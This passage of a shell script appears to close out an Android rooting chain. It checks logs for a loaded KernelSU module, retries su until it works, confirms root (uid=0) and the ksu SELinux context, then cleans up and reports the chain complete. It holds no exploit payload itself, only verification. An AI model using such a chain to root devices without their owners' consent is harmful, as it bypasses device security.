if ! grep -q 'WTRACE FINIT .* rc=0' "$LOGB" 2>/dev/null; then
    poison_fail "finit_module failed or was blocked (rc!=0); boot is spent — reboot required"
fi
if ! grep -q 'WTRACE FINIT kernelsu_live=true' "$LOGB" 2>/dev/null; then
    poison_fail "finit_module returned 0 but kernelsu module is not live; reboot required"
fi
say "kernelsu module live"

# ---------------------------------------------------------------- criteria
SU_OK=0
for i in 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16; do
    if su_ok; then SU_OK=1; break; fi
    sleep 0.5
done
if [ "$SU_OK" -ne 1 ]; then
    poison_fail "kernelsu module live but su not usable yet; reboot required (log=$LOGB)"
fi

S="$SU_PATH"
if [ -z "$S" ]; then
    S="$(find_su)"
fi
[ -n "$S" ] || poison_fail "su worked during the retry loop but no su path remained; reboot required"
OUT="$(timeout 20 "$S" -c 'id; cat /proc/self/attr/current; setenforce 1; getenforce' 2>&1)"
echo "$OUT"
case "$OUT" in
    *uid=0*) ;;
    *) poison_fail "su at $S did not return uid=0 during final check; reboot required" ;;
esac
case "$OUT" in *u:r:ksu:s0*) ;; *) poison_fail "su at $S did not return u:r:ksu:s0 during final check; reboot required" ;; esac
case "$OUT" in *Enforcing*) ;; *) say "warning: setenforce 1 did not report Enforcing" ;; esac
say "kernelsu module live=1"
echo "[ksu] handoff OK package=$PKG module=kernelsu"
echo "[+] fake chain complete"

rm -f "$BOOT_MARK"
rm -rf "$WORK"
exit 0
